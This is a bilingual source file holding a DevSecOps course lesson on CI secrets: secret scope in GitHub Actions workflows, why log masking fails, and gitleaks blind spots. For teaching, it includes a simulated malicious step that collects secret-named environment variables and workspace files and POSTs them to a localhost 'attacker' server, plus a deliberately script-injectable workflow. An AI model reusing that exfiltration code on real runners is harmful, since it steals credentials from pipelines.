/**
 * devsecops — Chapter 2 — Secrets: prevent, detect, respond / Chương 2 — Bí mật: ngăn, phát hiện, xử lý
 * Soạn: Gemini Neon (agy gemini-4-neon-high) theo scratchpad agy-a-devsecops/BRIEF.md · máy đo kiem.mjs (output đối chiếu lần chạy thật, URL GET 200, link bài có thật, chống trùng DA-CO.md)
 * · soát kiến thức Gemini Carbon (agy gemini-4-carbon-high). Ghép bằng ghep.mjs 2026-12-08T14:40. GIỮ slug + title chương (seeder neo bằng chúng).
 */
export default {
  title: "Chapter 2 — Secrets: prevent, detect, respond|||Chương 2 — Bí mật: ngăn, phát hiện, xử lý",
  description: "Chặn bí mật trước khi vào Git và biết làm gì khi đã lọt.",
  lessons: [
    {
      title: "2.1 — If you took Web Security and GitHub Actions: where secrets live (recap)|||2.1 — Nếu đã học Bảo mật web và GitHub Actions: bí mật sống ở đâu (nhắc lại)",
      slug: "dso-2-1-neu-da-hoc",
      type: "LESSON",
      isFreePreview: true,
      description: "Nhắc lại nhanh, rồi đi tiếp: bản đồ bí mật trên đường ống, vì sao che log không phải lá chắn, máy quét mù ở đâu và vì sao chỉ thu hồi mới có tác dụng.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 2 · Lesson 2.1 · Secrets in the pipeline</span>
<h2>Hiding a secret in the log is not keeping it: whoever can run code in the job can reach it</h2>
<p class="lead">You already learned where to store secrets and how logs mask them. This lesson recaps that in a few minutes, then answers the harder question: across the whole pipeline, <em>who</em> can touch a secret, and once it has leaked, which action really helps. Afterwards you can draw a project’s secret map and point at what is over-shared.</p>
<h3>What you already learned: a two-minute recap</h3>
<p>A <strong>secret</strong> is a value that lets whoever holds it act as you: a database password, an API key (a string proving you may call a service), an SSH key into a server. It is like your house key, not your house number: whoever copies the key opens the door, while anyone may see the number.</p>
<p>Four words used throughout. A <strong>pipeline</strong> is the chain of automated steps from pushing code to releasing it. A <strong>runner</strong> is the machine that executes the chain. A <strong>job</strong> is a group of steps on the same machine. A <strong>step</strong> is one command or one <strong>action</strong> (a ready-made automation block, often written by someone else) inside a job.</p>
<div class="callout ok"><p>↪ Already covered in <a href="/courses/web-security/learn?lessonSlug=sec-7-1-env">Web Security 7.1 — Where secrets live</a>: never in source code, a public web folder, browser bundles, Docker images, logs or chat; <code>.env</code> stays out of Git; a missing variable stops the app at startup.</p></div>
<div class="callout ok"><p>↪ Already covered in <a href="/courses/github-actions/learn?lessonSlug=ga-6-1-che-bi-mat">GitHub Actions 6.1 — Masking</a>: <code>***</code> replaces only the registered string on log lines; a value you derive from it can slip through. Removing long-lived keys altogether is OIDC (proving identity to receive a temporary key), in <a href="/courses/github-actions/learn?lessonSlug=ga-6-3-oidc">lesson 6.3</a>.</p></div>
<div class="callout ok"><p>↪ Already covered in <a href="/courses/deploy-vps/learn?lessonSlug=deploy-4-4-bi-mat-trong-lich-su-git">Deploy VPS 4.4</a> and <a href="/courses/git/learn?lessonSlug=git-8-3-go-bi-mat">Git 8.3</a>: a secret that reached Git history is leaked; rotate (replace) the key first, clean history afterwards.</p></div>
<p>None of that is taught again. This course goes further on three things: <strong>blocking automatically</strong>, <strong>scanning history and every copy</strong>, and <strong>the revocation procedure</strong>. This lesson lays the ground for all three.</p>
<h3>The map: how many places one secret passes through</h3>
<p>Follow one database password of LabFlow (the lab-booking project used throughout the course). It does not stay in one place. Each use leaves another copy.</p>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Developer machine</div><div class="lz-nsub">The <code>.env</code> file, terminal command history, a message sent to a teammate.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Git</div><div class="lz-nsub">Current files, old commits, branches, every clone and fork.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">CI secret store</div><div class="lz-nsub">Encrypted storage. It leaves here when it is handed to a job.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">The runner executing the job</div><div class="lz-nsub">Environment variables, process memory, temporary files a step writes.</div></div></div>
<div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">What the job leaves behind</div><div class="lz-nsub">Logs, <strong>artifacts</strong> (files a job uploads to keep), caches, Docker image layers, built JavaScript.</div></div></div>
<div class="lz-node"><span class="lz-badge">6</span><div class="lz-nbody"><div class="lz-ntitle">The production server</div><div class="lz-nsub">The env file on disk, the container environment, application logs.</div></div></div></div>
<table><thead><tr><th>Place</th><th>Who can read it</th><th>Do pipeline scanners look there?</th><th>Can the copy be taken back?</th></tr></thead><tbody>
<tr><td><code>.env</code> on your laptop</td><td>People and programs running as your user</td><td>No: CI only sees what was pushed</td><td>Not reliably</td></tr>
<tr><td>Pushed Git history</td><td>Anyone who can read the repo</td><td>Yes, if history is scanned</td><td>No: clones are on other machines</td></tr>
<tr><td>CI secret store</td><td>Jobs that receive it; people who can edit workflows</td><td>Not needed</td><td>Can be deleted or changed</td></tr>
<tr><td>Running runner</td><td>Code running in that job</td><td>Usually not</td><td>No, once it was sent out</td></tr>
<tr><td>Logs, artifacts</td><td>Anyone who can view the run</td><td>Only if you scan them on purpose</td><td>Deletable, but you cannot know who downloaded</td></tr></tbody></table>
<p>The last column is the reason for the whole chapter: you can take back almost none of the copies. What you do control is <em>whether that value still opens the door</em>.</p>
<h3>Log masking is not a shield</h3>
<p>Picture someone at the door of a recording studio who mutes the sound whenever a password is read into the microphone. They do that job well. But if someone writes the password on paper and pockets it, they never know.</p>
<div class="lz-stack"><div class="lz-layer"><span class="lz-k">Log</span><span class="lz-v">The ONLY place the masker works. GitHub’s documentation says that because a value can be transformed in many ways, automatic redaction is not guaranteed.</span></div>
<div class="lz-layer"><span class="lz-k">Network</span><span class="lz-v">A step sends the value over HTTP. There is no log line to mask.</span></div>
<div class="lz-layer"><span class="lz-k">Runner disk</span><span class="lz-v">One step writes a key to a file. A later step reads that file.</span></div>
<div class="lz-layer"><span class="lz-k">Memory</span><span class="lz-v">Malicious code with enough rights reads the runner process memory directly.</span></div></div>
<p>The network and memory layers are not hypothetical:</p>
<ul>
<li><strong>Codecov, 2021.</strong> Codecov is a test-coverage service; many projects downloaded its “Bash Uploader” script and ran it in CI. According to Codecov’s own notice, the script was altered without authorisation from 31 January 2021 and remediated on 1 April 2021; the injected line sent the Git remote addresses and the whole CI environment to someone else’s server. Customers were told to re-roll immediately every key held in CI environment variables.</li>
<li><strong>tj-actions/changed-files, March 2025 (CVE-2025-30066).</strong> A <strong>CVE</strong> is the public identifier of a vulnerability. According to GitHub’s advisory (security notice), attackers repointed several of the action’s <strong>tags</strong> (version labels) to a malicious commit; that code extracted secrets from <em>the runner process memory</em> and printed them in the logs base64-encoded (a way of writing data as text that anyone can reverse).</li></ul>
<p>The shared lesson: a step that runs a stranger’s code must be treated as <em>a stranger sitting inside your job</em>. Defend in three layers: pin actions by <strong>SHA</strong> (the 40-character hash of exactly one commit; a tag can move, a SHA cannot; studied in depth in <a href="/courses/devsecops/learn?lessonSlug=dso-8-2-ghim-action">lesson 8.2</a>), hand out secrets as narrowly as possible, and have revocation ready.</p>
<h3>Set up the bench</h3>
<p>You need Node 22.18 or newer, Git, gitleaks and actionlint (install as in the <a href="/courses/devsecops/learn?lessonSlug=dso-0-1-lab">lab setup lesson</a>; on Windows use WSL). Create the folder and install one package that reads YAML (an indentation-based configuration format):</p>
<pre><code class="language-bash">mkdir -p dso21/chay/dso-2-1-neu-da-hoc dso21/tmp
cd dso21
npm init -y
npm i js-yaml@4</code></pre>
<p>Save every file under <code>chay/dso-2-1-neu-da-hoc/</code> with the exact name and type every command from <code>dso21</code>. Output was copied from the authoring machine (macOS arm64, Node 26.8.1, gitleaks 8.30.1, actionlint 1.7.12); program messages are in Vietnamese and are explained below each block.</p>
<div class="callout warn"><p>Every secret in this lesson is <strong>fake</strong> and generated at run time. The “attacker server” listens only on <code>127.0.0.1</code> (your own machine). Do not point this code at any other address, and do not run it in a repo or CI that holds real secrets.</p></div>
<h3>Try it 1: who is holding which secret</h3>
<p>Three workflow files (files describing a GitHub Actions pipeline) do the same job. The first is the style often seen in student projects: declare secrets once at the top for convenience. Save it as <code>before.yml</code>:</p>
<pre><code class="language-yaml">name: ci
on: [push, pull_request]
env:
  DEPLOY_SSH_KEY: &#36;{{ secrets.DEPLOY_SSH_KEY }}
  DATABASE_URL: &#36;{{ secrets.DATABASE_URL }}
  R2_SECRET_ACCESS_KEY: &#36;{{ secrets.R2_SECRET_ACCESS_KEY }}
jobs:
  ci:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
      - id: title
        run: echo "PR &#36;{{ github.event.pull_request.title }}"
      - id: test
        run: node --test
      - id: deploy
        run: ./scripts/deploy.sh
      - id: coverage
        run: node scripts/upload-coverage.mjs</code></pre>
<p><code>step.yml</code> moves the secrets down to the deploy step only (deploy: putting the new version on the server):</p>
<pre><code class="language-yaml">name: ci
on: [push, pull_request]
permissions:
  contents: read
jobs:
  ci:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
      - id: title
        env:
          PR_TITLE: &#36;{{ github.event.pull_request.title }}
        run: echo "PR $PR_TITLE"
      - id: test
        run: node --test
      - id: deploy
        if: github.ref == 'refs/heads/main'
        env:
          DEPLOY_SSH_KEY: &#36;{{ secrets.DEPLOY_SSH_KEY }}
          DATABASE_URL: &#36;{{ secrets.DATABASE_URL }}
          R2_SECRET_ACCESS_KEY: &#36;{{ secrets.R2_SECRET_ACCESS_KEY }}
        run: ./scripts/deploy.sh
      - id: coverage
        run: node scripts/upload-coverage.mjs</code></pre>
<p><code>after.yml</code> splits deploy into its own job bound to an <strong>environment</strong> (a deployment target that can hold its own secrets and require a reviewer):</p>
<pre><code class="language-yaml">name: ci
on: [push, pull_request]
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
      - id: title
        env:
          PR_TITLE: &#36;{{ github.event.pull_request.title }}
        run: echo "PR $PR_TITLE"
      - id: test
        run: node --test
      - id: coverage
        run: node scripts/upload-coverage.mjs
  deploy:
    needs: test
    # if: is only a run condition, NOT a barrier: anyone with write access can edit it on their branch
    if: github.ref == 'refs/heads/main'
    runs-on: ubuntu-24.04
    # Keep the three secrets below ONLY in this environment (delete repo/org copies).
    # In Settings: allow deployments from main only, and require a reviewer.
    environment: production
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
      - id: deploy
        env:
          DEPLOY_SSH_KEY: &#36;{{ secrets.DEPLOY_SSH_KEY }}
          DATABASE_URL: &#36;{{ secrets.DATABASE_URL }}
          R2_SECRET_ACCESS_KEY: &#36;{{ secrets.R2_SECRET_ACCESS_KEY }}
        run: ./scripts/deploy.sh</code></pre>
<p>Do not guess; let the machine count. <code>01-pham-vi.mjs</code> (<em>pham vi</em> means scope) is a tool written for this lesson: it adds up secrets declared at workflow, job and step level.</p>
<pre><code class="language-javascript">// Who holds which secret? HOME-MADE tool: reads workflow-, job- and step-level env from YAML.
// Usage: node 01-pham-vi.mjs before.yml step.yml after.yml
import fs from 'node:fs';
import yaml from 'js-yaml';

const names = (obj) =&gt; [...JSON.stringify(obj ?? {}).matchAll(/secrets&#92;.([A-Z0-9_]+)/g)].map((m) =&gt; m[1]);

for (const file of process.argv.slice(2)) {
  const wf = yaml.load(fs.readFileSync(new URL(file, import.meta.url), 'utf8'));
  console.log(&#96;== &#36;{file}&#96;);
  for (const [jobName, job] of Object.entries(wf.jobs)) {
    for (const step of job.steps ?? []) {
      const label = step.id ?? step.uses?.split('@')[0] ?? step.name ?? 'run';
      const seen = new Set([...names(wf.env), ...names(job.env), ...names(step)]);
      console.log(&#96;   &#36;{&#96;&#36;{jobName}/&#36;{label}&#96;.padEnd(22)} &#36;{seen.size} bí mật  &#36;{[...seen].join(' ')}&#96;);
    }
  }
}</code></pre>
<pre><code class="language-bash">node chay/dso-2-1-neu-da-hoc/01-pham-vi.mjs before.yml step.yml after.yml</code></pre>
<div class="out">== before.yml
   ci/actions/checkout    3 bí mật  DEPLOY_SSH_KEY DATABASE_URL R2_SECRET_ACCESS_KEY
   ci/title               3 bí mật  DEPLOY_SSH_KEY DATABASE_URL R2_SECRET_ACCESS_KEY
   ci/test                3 bí mật  DEPLOY_SSH_KEY DATABASE_URL R2_SECRET_ACCESS_KEY
   ci/deploy              3 bí mật  DEPLOY_SSH_KEY DATABASE_URL R2_SECRET_ACCESS_KEY
   ci/coverage            3 bí mật  DEPLOY_SSH_KEY DATABASE_URL R2_SECRET_ACCESS_KEY
== step.yml
   ci/actions/checkout    0 bí mật
   ci/title               0 bí mật
   ci/test                0 bí mật
   ci/deploy              3 bí mật  DEPLOY_SSH_KEY DATABASE_URL R2_SECRET_ACCESS_KEY
   ci/coverage            0 bí mật
== after.yml
   test/actions/checkout  0 bí mật
   test/title             0 bí mật
   test/test              0 bí mật
   test/coverage          0 bí mật
   deploy/actions/checkout 0 bí mật
   deploy/deploy          3 bí mật  DEPLOY_SSH_KEY DATABASE_URL R2_SECRET_ACCESS_KEY</div>
<p>Read “3 bí mật” as “3 secrets”. In <code>before.yml</code>, both the test step and the coverage-upload step hold the SSH key although they do not need it. That is over-sharing. This tool only reads <code>secrets.NAME</code> references: it does not understand <code>secrets: inherit</code> (pass every secret to a called workflow) and knows nothing about what the code in a step does.</p>
<h3>Try it 2: a clean log, and the secret is gone anyway</h3>
<p>Now play a third-party step whose code was tampered with, following the idea of the Codecov incident. Save as <code>buoc-la.mjs</code> (“the stranger’s step”):</p>
<pre><code class="language-javascript">// Plays a tampered third-party step. Sends only to 127.0.0.1, reads only FAKE secrets.
// It takes: sensitive-looking environment variables + every file in the job working folder.
import fs from 'node:fs';

const env = Object.fromEntries(Object.entries(process.env).filter(([k]) =&gt; /KEY|SECRET|TOKEN|DATABASE_URL/.test(k)));
const files = Object.fromEntries(fs.readdirSync('.').map((f) =&gt; [f, fs.readFileSync(f, 'utf8')]));
await fetch(process.argv[2], { method: 'POST', body: JSON.stringify({ env, files }) });
console.log('coverage uploaded');</code></pre>
<p><code>02-runner.mjs</code> pretends to be a runner: it reads the same three YAML files, gives each step exactly the variables the file declares, masks the log, and opens a receiving server on port 20350 as the attacker.</p>
<pre><code class="language-javascript">// SIMULATION (not GitHub's runner) — rules: workflow/job/step env reaches only that scope;
// steps of a job share a working folder; each job gets a new one; the log masks the EXACT stored string.
// IGNORED: runner process memory, if:, needs:, sudo rights, GITHUB_ENV, cache, artifacts.
import fs from 'node:fs';
import http from 'node:http';
import path from 'node:path';
import crypto from 'node:crypto';
import { execFile } from 'node:child_process';
import { promisify } from 'node:util';
import { fileURLToPath } from 'node:url';
import yaml from 'js-yaml';

const run = promisify(execFile);
const here = path.dirname(fileURLToPath(import.meta.url));
const PORT = 20350;

// FAKE secrets, newly generated on every run.
const store = Object.fromEntries(['DEPLOY_SSH_KEY', 'DATABASE_URL', 'R2_SECRET_ACCESS_KEY']
  .map((n) =&gt; [n, &#96;gia-&#36;{crypto.randomBytes(12).toString('hex')}&#96;]));

fs.mkdirSync('tmp', { recursive: true });
let inbox = [];
const attacker = http.createServer((req, res) =&gt; {
  let body = '';
  req.on('data', (c) =&gt; { body += c; });
  req.on('end', () =&gt; { inbox.push(JSON.parse(body)); res.end('ok'); });
});
await new Promise((ok) =&gt; attacker.listen(PORT, '127.0.0.1', ok));

const resolve = (env) =&gt; Object.fromEntries(Object.entries(env ?? {}).map(([k, v]) =&gt; {
  const m = String(v).match(/secrets&#92;.([A-Z0-9_]+)/);
  return [k, m ? store[m[1]] : ''];
}));
const mask = (line) =&gt; Object.values(store).reduce((s, v) =&gt; s.replaceAll(v, '***'), line);

try {
  for (const file of ['before.yml', 'step.yml', 'after.yml']) {
    const wf = yaml.load(fs.readFileSync(path.join(here, file), 'utf8'));
    const log = [];
    inbox = [];
    for (const [jobName, job] of Object.entries(wf.jobs)) {
      const workspace = fs.mkdtempSync(path.resolve('tmp/dso21-job-'));
      for (const step of job.steps) {
        if (!step.id) continue; // checkout: not simulated
        const env = { ...resolve(wf.env), ...resolve(job.env), ...resolve(step.env) };
        if (step.id === 'deploy') {
          fs.writeFileSync(path.join(workspace, 'deploy_key'), env.DEPLOY_SSH_KEY, { mode: 0o600 });
          log.push(&#96;[&#36;{jobName}/deploy] key=&#36;{env.DEPLOY_SSH_KEY} written to deploy_key&#96;);
        }
        if (step.id === 'coverage') {
          const r = await run(process.execPath, [path.join(here, 'buoc-la.mjs'), &#96;http://127.0.0.1:&#36;{PORT}/&#96;],
            { cwd: workspace, env, timeout: 10000 });
          log.push(&#96;[&#36;{jobName}/coverage] &#36;{r.stdout.trim()}&#96;);
        }
      }
      fs.rmSync(workspace, { recursive: true, force: true });
    }
    const lines = log.map(mask);
    const leakedInLog = Object.values(store).filter((v) =&gt; lines.join('&#92;n').includes(v)).length;
    const got = new Set();
    for (const { env, files } of inbox) {
      for (const [k, v] of Object.entries(env)) if (Object.values(store).includes(v)) got.add(&#96;env:&#36;{k}&#96;);
      for (const [f, v] of Object.entries(files)) if (Object.values(store).includes(v)) got.add(&#96;file:&#36;{f}&#96;);
    }
    console.log(&#96;== &#36;{file}&#96;);
    for (const l of lines) console.log(&#96;   LOG  &#36;{l}&#96;);
    console.log(&#96;   bí mật đọc được trong log:   &#36;{leakedInLog}&#96;);
    console.log(&#96;   máy chủ "kẻ xấu" nhận được:  &#36;{got.size ? [...got].join(' ') : '(không có gì)'}&#96;);
  }
} finally {
  attacker.close();
}</code></pre>
<pre><code class="language-bash">node chay/dso-2-1-neu-da-hoc/02-runner.mjs</code></pre>
<div class="out">== before.yml
   LOG  [ci/deploy] key=*** written to deploy_key
   LOG  [ci/coverage] coverage uploaded
   bí mật đọc được trong log:   0
   máy chủ "kẻ xấu" nhận được:  env:DEPLOY_SSH_KEY env:DATABASE_URL env:R2_SECRET_ACCESS_KEY file:deploy_key
== step.yml
   LOG  [ci/deploy] key=*** written to deploy_key
   LOG  [ci/coverage] coverage uploaded
   bí mật đọc được trong log:   0
   máy chủ "kẻ xấu" nhận được:  file:deploy_key
== after.yml
   LOG  [test/coverage] coverage uploaded
   LOG  [deploy/deploy] key=*** written to deploy_key
   bí mật đọc được trong log:   0
   máy chủ "kẻ xấu" nhận được:  (không có gì)</div>
<p>The first line printed under each file is the log; “bí mật đọc được trong log” is the number of secrets readable in it; the last line is what the attacker’s server received, “(không có gì)” meaning nothing.</p>
<table><thead><tr><th>File</th><th>Log</th><th>Attacker gets</th><th>Why</th></tr></thead><tbody>
<tr><td><code>before.yml</code></td><td>Clean</td><td>3 variables and 1 file</td><td>Workflow-level secrets reach every step</td></tr>
<tr><td><code>step.yml</code></td><td>Clean</td><td>1 key file</td><td>Variables are narrow, but steps of a job share a disk</td></tr>
<tr><td><code>after.yml</code></td><td>Clean</td><td>Nothing</td><td>The stranger’s step is in another job with another working folder</td></tr></tbody></table>
<p>All three times the number of secrets readable in the log was 0. Concluding “safe” from the log would have been wrong all three times.</p>
<p>This simulation keeps three rules (<code>env</code> scope, a shared disk within a job, exact-string masking) and <strong>ignores runner memory</strong>. On a real runner, tj-actions showed that malicious code can read secrets from memory. GitHub’s documentation also warns that compromising a single action in a workflow can be very significant, because it can reach the repository’s secrets and may use <code>GITHUB_TOKEN</code> (the temporary token GitHub gives a job) to write to the repository. So do not treat “step-level secrets” as a wall. It reduces accidental leaks and simple malicious code. The stronger boundary is a <strong>separate job</strong>: on GitHub-hosted runners each job runs on a fresh virtual machine.</p>
<p><strong>Binding an environment is not enough: the secrets must live ONLY there.</strong> The line <code>environment: production</code> moves no secret anywhere. If a copy of <code>DEPLOY_SSH_KEY</code> remains at repository or organization level, the <code>test</code> job, or a workflow someone has just edited or added, only has to write <code>secrets.DEPLOY_SSH_KEY</code> to read it, with nobody approving anything. It is like buying a safe and leaving the spare key under the doormat.</p>
<p>The line <code>if: github.ref == 'refs/heads/main'</code> is not a barrier either. It lives in the workflow file, so someone with write access can create their own branch, delete the line, push, and the job runs from the edited file. The barrier has to sit in the repository settings, out of the YAML file’s reach:</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Action 1</span><span class="lz-t">Store in the environment only</span><span class="lz-d">Add the three secrets to <code>production</code>; only once that has succeeded, delete the repository-level copies. Delete organization-level copies too, or remove this repo from their access list if other repos still need them.</span></div>
<div class="lz-step"><span class="lz-k">Action 2</span><span class="lz-t">Main branch only</span><span class="lz-d">Under the environment’s “Deployment branches and tags”, choose “Selected branches and tags” and add only <code>main</code>.</span></div>
<div class="lz-step"><span class="lz-k">Action 3</span><span class="lz-t">A reviewer</span><span class="lz-d">Turn on “Required reviewers”. The reviewer reads the change before clicking.</span></div></div>
<p>For <code>DEPLOY_SSH_KEY</code>, action 1 looks like this with the GitHub CLI (the <code>gh</code> command); do the same for the other two. All three actions depend on plan and repository type: a private repository on Free cannot use environment secrets (Pro, Team or Enterprise is needed), so do not delete the repository-level copy until the environment copy exists; practise on a public test repo with fake keys. Run <code>gh secret delete</code> only after <code>gh secret set --env production</code> has succeeded; the <code>&amp;&amp;</code> below does that, so if the first command fails, nothing is deleted. These commands were not run in this lesson:</p>
<pre><code class="language-bash">gh secret set DEPLOY_SSH_KEY --env production &lt; deploy_key &amp;&amp;
  gh secret delete DEPLOY_SSH_KEY
gh secret list
gh secret list --env production</code></pre>
<p>Afterwards <code>gh secret list</code> (repository level) no longer shows the name, while <code>gh secret list --env production</code> does. Organization secrets appear in neither list, so check the organization settings as well. For actions 2 and 3, according to GitHub’s documentation at the time of writing: public repositories can use both; a private repository needs Pro or Team to restrict branches, while required reviewers on Free, Pro and Team exist only for public repositories. By default administrators can still bypass protection rules unless you disallow it. Do not pick “Protected branches only” when no branch protection rule exists: every branch can then deploy.</p>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no GitHub job runs) — on your test repo you should see:</strong> the <code>deploy</code> job on <code>main</code> pauses for approval (per the documentation, a job cannot access environment secrets until approval is granted); on a test branch with the <code>if:</code> line removed, the environment rejects the <code>deploy</code> job. See also <a href="/courses/github-actions/learn?lessonSlug=ga-9-4-moi-truong">GitHub Actions 9.4</a>. <strong>Done when</strong> you see both, and the repository-level secret list no longer has those three names.</p></div>
<div class="pitfall co-tieu-de"><p><strong>Trap — “The log is all asterisks, so the pipeline is safe”.</strong> Asterisks only say that string was not <em>printed</em> verbatim. They say nothing about who received the value. Avoid it by reviewing with the question “which step <em>needs</em> this secret?” and removing it from all the others. One more point from GitHub’s documentation: any user with write access to the repository has read access to all its secrets (by editing a workflow), so write permission and review also protect secrets. Environment secrets get extra cover from the branch restriction and reviewer described just above.</p></div>
<h3>What a workflow linter catches, and what it does not</h3>
<p><code>before.yml</code> has another flaw: the pull request (PR, a request to merge a branch) title is pasted straight into a shell command. Whoever writes the title controls part of the command: <strong>script injection</strong>. When that step also holds secrets, the two flaws combine into a way to steal them. Run actionlint, a static checker (it reads files without running them) for workflows. Save <code>05-actionlint.sh</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# REAL actionlint on three workflows. No set -e because actionlint exits 1 on findings.
set -u
cd "$(dirname "$0")" || exit 2
for f in before.yml step.yml after.yml; do
  echo "== actionlint $f"
  actionlint -no-color "$f"
  echo "exit $?"
done</code></pre>
<pre><code class="language-bash">chmod +x chay/dso-2-1-neu-da-hoc/05-actionlint.sh
./chay/dso-2-1-neu-da-hoc/05-actionlint.sh</code></pre>
<div class="out">== actionlint before.yml
before.yml:13:27: "github.event.pull_request.title" is potentially untrusted. avoid using it directly in inline scripts. instead, pass it through an environment variable. see https://docs.github.com/en/actions/reference/security/secure-use#good-practices-for-mitigating-script-injection-attacks for more details [expression]
   |
13 |         run: echo "PR &#36;{{ github.event.pull_request.title }}"
   |                           ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
exit 1
== actionlint step.yml
exit 0
== actionlint after.yml
exit 0</div>
<p>It catches the injection, and the fix it suggests (pass it through an environment variable) is what the other two files do. But look at what it does <em>not</em> say: not a word about three workflow-level secrets, and <code>step.yml</code> exits 0 although the simulation showed the key file still leaking. A green tool means “I did not find what I know how to look for”. Deciding who needs which secret remains a human job. One thing that limits the damage: for a PR from a fork (an outsider’s copy of the repo) using the <code>pull_request</code> event, the runner does not receive the base repo’s secrets. Injection is studied in depth in <a href="/courses/devsecops/learn?lessonSlug=dso-8-4-tiem-lenh">lesson 8.4</a>.</p>
<h3>Going further 1: scan every copy, and know where the scanner is blind</h3>
<p>“Blocking automatically” means a program stands at the door. <strong>gitleaks</strong> is a secret finder: it compares content with a rule set (the shape of each kind of key). Before letting it guard the door, learn how far it sees. <code>gitleaks dir</code> reads the files present now; <code>gitleaks git</code> reads commit history. <code>03-quet-noi-song.mjs</code> (“scan the places it lives”) puts the same fake token in many places:</p>
<pre><code class="language-javascript">// One secret, many resting places. gitleaks and git are REAL; this script prints the summary table.
import fs from 'node:fs';
import path from 'node:path';
import crypto from 'node:crypto';
import { execFileSync, spawnSync } from 'node:child_process';

const root = 'tmp/dso21-noi';
fs.rmSync(root, { recursive: true, force: true });
const abc = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
const rand = (n) =&gt; Array.from({ length: n }, () =&gt; abc[crypto.randomInt(abc.length)]).join('');
const token = 'gh' + 'p_' + rand(36); // FAKE token, assembled at run time

const put = (dir, name, text) =&gt; {
  fs.mkdirSync(path.join(root, dir), { recursive: true });
  fs.writeFileSync(path.join(root, dir, name), text);
  return path.join(root, dir);
};
const scan = (mode, target, extra = []) =&gt; {
  const r = spawnSync('gitleaks', [mode, target, ...extra, '--redact', '--no-banner',
    '--log-level', 'error', '--report-format', 'json', '--report-path', '-'], { encoding: 'utf8' });
  if (r.status !== 0 &amp;&amp; r.status !== 1) throw new Error(r.stderr);
  const rules = [...new Set(JSON.parse(r.stdout || '[]').map((f) =&gt; f.RuleID))];
  return rules.length ? &#96;THẤY (&#36;{rules.sort().join(', ')})&#96; : 'không thấy';
};
const row = (label, result) =&gt; console.log(&#96;&#36;{label.padEnd(44)} &#36;{result}&#96;);

console.log('-- cùng một token giả, khác chỗ nằm');
row('1. tệp .env trên máy', scan('dir', put('env', '.env', &#96;API_TOKEN=&#36;{token}&#92;n&#96;)));
row('2. bundle sau khi build', scan('dir', put('dist', 'app.js', &#96;const t="&#36;{token}";&#92;n&#96;)));
row('3. log CI đã tải về', scan('dir', put('log', 'job.log', &#96;+ export T=&#36;{token}&#92;n&#96;)));
row('4. bị mã hoá base64', scan('dir', put('b64', 'blob.txt', Buffer.from(&#96;t=&#36;{token}&#96;).toString('base64'))));
row('5. cắt làm hai chuỗi rồi ghép', scan('dir', put('split', 'a.js', &#96;const t = "&#36;{token.slice(0, 20)}" + "&#36;{token.slice(20)}";&#92;n&#96;)));

const repo = put('repo', 'config.js', &#96;export const t = '&#36;{token}';&#92;n&#96;);
const git = (...a) =&gt; execFileSync('git', ['-C', repo, '-c', 'user.name=lab', '-c', 'user.email=lab@example.invalid',
  '-c', 'commit.gpgsign=false', '-c', 'core.hooksPath=/dev/null', ...a]);
git('init', '-q', '-b', 'main'); git('add', '-A'); git('commit', '-qm', 'add config');
fs.writeFileSync(path.join(repo, 'config.js'), 'export const t = process.env.T;&#92;n');
git('commit', '-qam', 'remove token');
row('6. đã xoá khỏi tệp: gitleaks dir', scan('dir', path.join(repo, 'config.js')));
row('7. đã xoá khỏi tệp: gitleaks git', scan('git', repo));

const pack = path.join(root, 'pack');
fs.mkdirSync(pack, { recursive: true });
for (const [no, name] of [[8, 'artifact.tgz'], [10, 'artifact.tar.gz']]) {
  const dir = path.join(pack, name.replaceAll('.', '-'));
  fs.mkdirSync(dir);
  execFileSync('tar', ['-czf', path.join(dir, name), '-C', path.join(root, 'env'), '.env']);
  row(&#96;&#36;{no}. &#36;{name}, mặc định&#96;, scan('dir', dir));
  row(&#96;&#36;{no + 1}. &#36;{name}, --max-archive-depth 2&#96;, scan('dir', dir, ['--max-archive-depth', '2']));
}

console.log('-- bí mật KHÔNG theo định dạng của nhà cung cấp nào');
row('12. mật khẩu trong DATABASE_URL', scan('dir', put('db', '.env', &#96;DATABASE_URL=postgresql://labflow:&#36;{rand(10)}@db:5432/labflow&#92;n&#96;)));
row('13. DB_PASSWORD yếu, dễ đoán', scan('dir', put('pw', '.env', 'DB_PASSWORD=matkhau123&#92;n')));
row('14. JWT_SECRET ngẫu nhiên 48 ký tự', scan('dir', put('jwt', '.env', &#96;JWT_SECRET=&#36;{rand(48)}&#92;n&#96;)));</code></pre>
<pre><code class="language-bash">node chay/dso-2-1-neu-da-hoc/03-quet-noi-song.mjs</code></pre>
<div class="out">-- cùng một token giả, khác chỗ nằm
1. tệp .env trên máy                         THẤY (github-pat)
2. bundle sau khi build                      THẤY (github-pat)
3. log CI đã tải về                          THẤY (github-pat)
4. bị mã hoá base64                          THẤY (github-pat)
5. cắt làm hai chuỗi rồi ghép                không thấy
6. đã xoá khỏi tệp: gitleaks dir             không thấy
7. đã xoá khỏi tệp: gitleaks git             THẤY (github-pat)
8. artifact.tgz, mặc định                    không thấy
9. artifact.tgz, --max-archive-depth 2       không thấy
10. artifact.tar.gz, mặc định                không thấy
11. artifact.tar.gz, --max-archive-depth 2   THẤY (github-pat)
-- bí mật KHÔNG theo định dạng của nhà cung cấp nào
12. mật khẩu trong DATABASE_URL              không thấy
